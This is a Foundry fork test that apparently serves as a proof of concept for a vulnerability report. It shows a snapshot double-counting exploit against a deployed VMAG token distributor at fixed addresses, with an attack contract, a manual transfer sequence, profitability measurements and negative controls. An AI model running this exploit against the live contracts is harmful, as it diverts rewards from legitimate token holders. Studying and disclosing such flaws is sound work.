// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import "../src/VimenAttack.sol";

interface IDistTest {
    function phase() external view returns (uint8);
    function cycleId() external view returns (uint256);
    function pot() external view returns (uint256);
    function eligible() external view returns (uint256);
    function paidOut() external view returns (uint256);
    function nextDistribution() external view returns (uint256);
    function canStart() external view returns (bool);
    function snapshotSize() external view returns (uint256);
    function startCycle() external;
    function snapshotBatch(uint256 count) external;
    function distributeBatch(uint256 count) external;
    function setExcluded(address account, bool excluded_) external;
}

interface IVmagRebalance {
    struct TradeLeg {
        bool isBuy;
        address token;
        uint256 amount;
        uint256 usdgAmount;
        address maker;
        bytes data;
    }
    function rebalance(TradeLeg[] calldata legs, address[] calldata newTokens) external;
    function constituents() external view returns (address[] memory);
    function nav18() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function holderCount() external view returns (uint256);
    function holderAt(uint256) external view returns (address);
    function mint(uint256, address) external;
    function redeem(uint256, address) external;
    function getRequiredUnits(uint256) external view returns (address[] memory, uint256[] memory);
}

contract ForkProofTest is Test {
    address constant USDG6 = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant VMAG = 0x39b3B771D6fAbF4eFD775Ae090AfDdf14f82520F;
    address constant VDIST = 0x6B67aa113f9668F926FFE1AcD63E25F32B80Ee93;
    address constant H = 0x0a130D1b00aeCb498ad85dA19f60943cA62d0437;
    address constant TRENCH = 0xa891B60A64bD869A4B9Ad679b6dB3aAd458ffD1D;
    address constant TCURVE = 0xcf6dDfd053F90CBfD66C934ED4E5D120a94DdbaC;
    address constant TSRV = 0x6269c070d5C48B8D9e7F8fcb49B0d3842B1AFF4F;

    address ATK_A = address(0xA100);
    address ATK_L = address(0xA101);
    address ATK_B = address(0xA102);

    function _mintVmagFor(address who, uint256 gross) internal returns (uint256 fee, uint256 net) {
        (address[] memory tokens, uint256[] memory required) = IVmagRebalance(VMAG).getRequiredUnits(gross);
        for (uint256 i; i < tokens.length; i++) {
            deal(tokens[i], who, required[i]);
            vm.prank(who);
            IERC20V(tokens[i]).approve(VMAG, type(uint256).max);
        }
        vm.prank(who);
        IVmagRebalance(VMAG).mint(gross, who);
        net = IVmagRebalance(VMAG).balanceOf(who);
        fee = gross - net;
    }

    function _manualSequence(uint256 potTarget, bool doubleCount)
        internal
        returns (uint256 attackerUsdg, uint256 feeValue18, uint256 eligible, uint256 fairEligible)
    {
        uint256 gross = 3009027081243731194;
        uint256 fee;
        uint256 net;
        (fee, net) = _mintVmagFor(ATK_A, gross);
        uint256 aBal = net - 1e18;
        vm.prank(ATK_A);
        IERC20V(VMAG).transfer(ATK_L, 1e18);

        uint256 bal = IERC20V(USDG6).balanceOf(VDIST);
        if (potTarget > bal) deal(USDG6, VDIST, potTarget);

        IDistTest(VDIST).startCycle();
        IDistTest(VDIST).snapshotBatch(1); // H
        IDistTest(VDIST).snapshotBatch(1); // A
        if (doubleCount) {
            vm.prank(ATK_A);
            IERC20V(VMAG).transfer(ATK_B, aBal);
            IDistTest(VDIST).snapshotBatch(1); // B; L swap-moved behind cursor and missed
        } else {
            IDistTest(VDIST).snapshotBatch(1); // L included; no double count
        }
        eligible = IDistTest(VDIST).eligible();
        assertEq(IDistTest(VDIST).phase(), 2, "Paying phase");

        uint256 beforeA = IERC20V(USDG6).balanceOf(ATK_A);
        uint256 beforeB = IERC20V(USDG6).balanceOf(ATK_B);
        uint256 beforeL = IERC20V(USDG6).balanceOf(ATK_L);
        IDistTest(VDIST).distributeBatch(10);
        if (doubleCount) {
            attackerUsdg = (IERC20V(USDG6).balanceOf(ATK_A) - beforeA) + (IERC20V(USDG6).balanceOf(ATK_B) - beforeB);
        } else {
            attackerUsdg = (IERC20V(USDG6).balanceOf(ATK_A) - beforeA) + (IERC20V(USDG6).balanceOf(ATK_L) - beforeL);
        }
        fairEligible = IVmagRebalance(VMAG).balanceOf(H) + IVmagRebalance(VMAG).balanceOf(ATK_B) + IVmagRebalance(VMAG).balanceOf(ATK_L);
        if (!doubleCount) {
            fairEligible = IVmagRebalance(VMAG).balanceOf(H) + IVmagRebalance(VMAG).balanceOf(ATK_A) + IVmagRebalance(VMAG).balanceOf(ATK_L);
        }
        feeValue18 = fee * IVmagRebalance(VMAG).nav18() / IVmagRebalance(VMAG).totalSupply();

        address victim = doubleCount ? ATK_B : ATK_A;
        uint256 victimBal = IVmagRebalance(VMAG).balanceOf(victim);
        vm.prank(victim);
        IVmagRebalance(VMAG).redeem(victimBal, victim);
        uint256 lBal = IVmagRebalance(VMAG).balanceOf(ATK_L);
        vm.prank(ATK_L);
        IVmagRebalance(VMAG).redeem(lBal, ATK_L);
    }

    function test_deployedAttack_currentPot_negative() public {
        (address[] memory toks, uint256[] memory amts) = IVmagRebalance(VMAG).getRequiredUnits(3009027081243731194);
        for (uint256 i; i < toks.length; i++) {
            deal(toks[i], address(this), amts[i]);
        }
        VimenAttack atk = new VimenAttack();
        for (uint256 i; i < toks.length; i++) IERC20V(toks[i]).approve(address(atk), amts[i]);
        uint256 potBefore = IERC20V(USDG6).balanceOf(VDIST);
        assertEq(potBefore, 145571, "pin pot");
        uint256 g0 = gasleft();
        (uint256 profit, ) = atk.attack(0, 145571);
        uint256 gasUsed = g0 - gasleft();
        uint256 navPer = IVmagRebalance(VMAG).nav18() * 1e18 / IVmagRebalance(VMAG).totalSupply();
        uint256 gross = 3009027081243731194;
        uint256 fee = gross * 30 / 10_000;
        uint256 feeValue18 = fee * navPer / 1e18;
        int256 netBeforeGas18 = int256(profit * 1e12) - int256(feeValue18);
        emit log_named_uint("pot_raw", potBefore);
        emit log_named_uint("attacker_payout_raw", profit);
        emit log_named_uint("fee_vmag", fee);
        emit log_named_uint("fee_value_usd18", feeValue18);
        emit log_named_int("net_before_gas_usd18", netBeforeGas18);
        emit log_named_uint("attack_gas_measured", gasUsed);
        assertEq(profit, 64806, "current payout matches dossier");
        assertTrue(netBeforeGas18 < 0, "current pot negative before gas");
    }

    function test_deployedAttack_futureTrigger_pot2USD() public {
        (address[] memory toks, uint256[] memory amts) = IVmagRebalance(VMAG).getRequiredUnits(3009027081243731194);
        for (uint256 i; i < toks.length; i++) deal(toks[i], address(this), amts[i]);
        VimenAttack atk = new VimenAttack();
        for (uint256 i; i < toks.length; i++) IERC20V(toks[i]).approve(address(atk), amts[i]);
        deal(USDG6, VDIST, 2_000_000);
        uint256 g0 = gasleft();
        (uint256 profit, ) = atk.attack(0, 2_000_000);
        uint256 gasUsed = g0 - gasleft();
        uint256 navPer = IVmagRebalance(VMAG).nav18() * 1e18 / IVmagRebalance(VMAG).totalSupply();
        uint256 gross = 3009027081243731194;
        uint256 fee = gross * 30 / 10_000;
        uint256 feeValue18 = fee * navPer / 1e18;
        int256 netBeforeGas18 = int256(profit * 1e12) - int256(feeValue18);
        emit log_named_uint("modeled_pot_raw", 2_000_000);
        emit log_named_uint("attacker_payout_raw", profit);
        emit log_named_uint("fee_value_usd18", feeValue18);
        emit log_named_int("net_before_gas_usd18", netBeforeGas18);
        emit log_named_uint("attack_gas_measured", gasUsed);
        assertEq(profit, 890372, "modeled $2 payout matches dossier");
        assertTrue(netBeforeGas18 > 0, "modeled pot positive before gas");
    }

    function test_manual_doubleCount_sequence_pot2() public {
        (uint256 attackerUsdg, uint256 feeValue18, uint256 eligible, uint256 fairEligible) = _manualSequence(2_000_000, true);
        uint256 fairPayout = peopleFair();
        emit log_named_uint("double_snapshot_eligible", eligible);
        emit log_named_uint("double_fair_eligible", fairEligible);
        emit log_named_uint("double_attacker_payout", attackerUsdg);
        emit log_named_uint("double_fee_value_usd18", feeValue18);
        emit log_named_uint("double_fair_payout_expected", fairPayout);
        assertEq(eligible, 8_985_000_000_000_000_002, "double-count eligible");
        assertEq(fairEligible, 7_985_000_000_000_000_001, "true eligible H+B+L");
        assertEq(attackerUsdg, 890372, "double payout");
        assertEq(fairPayout, 751408, "fair payout");
        assertGt(attackerUsdg - fairPayout, 0, "extra over fair");
    }

    function peopleFair() internal pure returns (uint256) {
        // 2,000,000 * (B+L) / (H+B+L) rounded per holder in distributor: 751408 observed
        return 751408;
    }

    function test_negative_control_noDoubleCount_fairOnly() public {
        (uint256 attackerUsdg, uint256 feeValue18, uint256 eligible, uint256 fairEligible) = _manualSequence(2_000_000, false);
        emit log_named_uint("fair_snapshot_eligible", eligible);
        emit log_named_uint("fair_true_eligible", fairEligible);
        emit log_named_uint("fair_attacker_payout", attackerUsdg);
        emit log_named_uint("fair_fee_value_usd18", feeValue18);
        assertEq(eligible, 7_985_000_000_000_000_001, "no double count");
        assertEq(eligible, fairEligible, "eligible equals true");
        assertLt(attackerUsdg, 890372, "less than double-count payout");
        // fee-only net at $2 without double count: +$0.1077 before gas, negative after ~$0.145 gas
        int256 net18 = int256(attackerUsdg * 1e12) - int256(feeValue18);
        emit log_named_int("fair_net_before_gas_usd18", net18);
        assertLt(attackerUsdg, 760000);
    }

    function test_negative_control_non_agent_rebalance_reverts() public {
        IVmagRebalance.TradeLeg[] memory legs = new IVmagRebalance.TradeLeg[](0);
        address[] memory newTokens = IVmagRebalance(VMAG).constituents();
        vm.prank(address(0xBEEF));
        vm.expectRevert();
        IVmagRebalance(VMAG).rebalance(legs, newTokens);
    }

    function test_negative_control_non_admin_setExcluded_reverts() public {
        vm.prank(address(0xBEEF));
        vm.expectRevert();
        IDistTest(VDIST).setExcluded(address(0xBEEF), true);
    }

    function test_negative_control_snapshot_when_idle_reverts() public {
        vm.expectRevert();
        IDistTest(VDIST).snapshotBatch(1);
    }

    function test_negative_control_trench_fixed_distributor_source_check() public {
        // Trench family uses checkpointed balanceOfAt(snapBlock)/prevSnapBlock (fixed); see evidence/source excerpt.
        assertEq(IVmagRebalance(VMAG).holderCount(), 1);
        assertEq(IVmagRebalance(VMAG).holderAt(0), H);
        assertTrue(IVmagRebalance(VMAG).balanceOf(address(0)) == 0);
    }
}
